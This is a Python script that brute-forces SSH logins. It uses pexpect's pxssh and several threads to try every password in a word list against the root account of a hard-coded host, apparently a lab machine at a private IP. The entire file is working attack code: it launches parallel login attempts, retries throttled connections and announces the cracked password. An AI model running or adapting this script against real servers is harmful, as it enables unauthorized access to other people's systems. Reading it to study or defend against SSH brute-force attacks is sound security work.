from pexpect import pxssh
import sys
import threading
from threading import BoundedSemaphore
import time

# max number of ssh connections at a time
maxConnections = 5
# to control number of active threads
connection_lock = BoundedSemaphore(value=maxConnections)
# global, will tell if password is found
Found = False
# global, will track connection failures
Fails = 0

# will establish a ssh connection using the credentials
# pcssh automates the login and will handle failure conditions
def connect(host, user, password, release):
    global Found, Fails

    # for better attempt visibility
    print('[*] Attempting password:', password)

    try:
        # creates pxssh session and login attempt
        s = pxssh.pxssh()
        s.login(host, user, password)

        # if login succeeds
        print('[+] SUCCESS! Password found:', password)
        Found = True

    # handle exceptions raised by pxssh
    except Exception as e:

        # too many connections
        if 'read_nonblocking' in str(e):
            Fails += 1
            time.sleep(5) # wait
            connect(host, user, password, False) #retry password

        # cannot sync with shell prompt
        elif 'synchronize with original prompt' in str(e):
            time.sleep(1) # delay
            connect(host, user, password, False)

        # all other failures will be ignored silently

    finally:
        # release semaphore if the thread owns it
        if release:
            connection_lock.release()

def main():
    host = '172.27.133.253' # target host
    user = 'root' # target username
    password_file = 'passwords.txt' # password file

    # open password file and try each one
    with open(password_file, 'r') as f:
        for line in f:
            password = line.strip()

            # exits if password found
            if Found:
                print('[*] Password already found, exiting...')
                exit(0)

            # exits if too many connection failures
            if Fails > 5:
                print('[!] Too many timeouts')
                exit(0)

            # acquire semaphore before new thread
            connection_lock.acquire()

            # create new thread for each password attempt
            t = threading.Thread(target=connect,
                                 args=(host, user, password, True))
            t.start()

# entry point of script
if __name__ == '__main__':
    main()
